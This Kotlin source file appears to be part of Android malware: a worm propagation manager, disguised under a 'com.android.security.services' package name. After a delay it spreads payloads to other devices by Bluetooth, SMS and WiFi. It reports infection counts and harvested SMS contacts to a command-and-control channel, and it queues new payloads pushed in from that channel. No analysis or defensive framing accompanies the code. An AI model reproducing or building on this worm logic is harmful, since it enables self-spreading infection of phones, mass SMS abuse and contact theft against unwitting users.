package com.android.security.services.worm

import android.content.Context
import com.android.security.services.transport.C2Output
import kotlinx.coroutines.*

class WormPropagationManager(
    private val ctx: Context,
    private val scope: CoroutineScope
) {
    private val btPropagator = BluetoothPropagator(ctx)
    private val smsPropagator = SmsPropagator(ctx)
    private val wifiPropagator = WifiPropagator(ctx)
    private var output: C2Output? = null
    private var propagationJob: Job? = null
    private var lastReportTime = 0L

    fun setOutput(d: C2Output?) { output = d }
    fun isRunning(): Boolean = propagationJob?.isActive == true

    fun getBtPropagator(): BluetoothPropagator = btPropagator
    fun getSmsPropagator(): SmsPropagator = smsPropagator
    fun getWifiPropagator(): WifiPropagator = wifiPropagator
    fun getBtInfections(): Int = btPropagator.getTotalInfections()
    fun getSmsSent(): Int = smsPropagator.getTotalSent()
    fun getWifiInfections(): Int = wifiPropagator.getTotalInfections()

    private val payloadQueue = mutableListOf<String>()

    fun start() {
        propagationJob = scope.launch {
            delay(120_000L)
            while (isActive) {
                try {
                    val btCount = btPropagator.scanAndPropagate()
                    if (btCount > 0) output?.sendMsg(":satellite: **Bluetooth propagation** — infected $btCount devices")

                    val smsCount = smsPropagator.propagate()
                    if (smsCount > 0) output?.sendMsg(":satellite: **SMS propagation** — sent $smsCount messages")

                    val wifiCount = wifiPropagator.propagate()
                    if (wifiCount > 0) output?.sendMsg(":satellite: **WiFi propagation** — infected $wifiCount peers")

                    if (payloadQueue.isNotEmpty()) {
                        val pkg = payloadQueue.removeFirst()
                        btPropagator.setPayload(pkg)
                        smsPropagator.setPayload(pkg)
                        wifiPropagator.setPayload(pkg)
                    }
                } catch (_: Exception) {}
                delay(3_600_000L)
            }
        }
    }

    fun handlePayload(target: String) {
        payloadQueue.add(target)
        output?.sendMsg(":satellite: **Payload queued for propagation**: `$target`")
        if (!isRunning()) start()
    }

    fun stop() {
        propagationJob?.cancel()
        wifiPropagator.stopServer()
    }

    fun getStatusReport(): String {
        val sb = StringBuilder()
        sb.appendLine(":satellite: **Propagation Report**")
        sb.appendLine("├ Bluetooth infections: ${btPropagator.getTotalInfections()}")
        sb.appendLine("├ Bluetooth devices seen: ${btPropagator.getSeenDevices()}")
        sb.appendLine("├ SMS messages sent: ${smsPropagator.getTotalSent()}")
        sb.appendLine("├ SMS contacts harvested: ${smsPropagator.getTotalHarvested()}")
        sb.appendLine("├ WiFi peer infections: ${wifiPropagator.getTotalInfections()}")
        sb.appendLine("└ Propagation active: ${propagationJob?.isActive == true}")
        return sb.toString()
    }
}
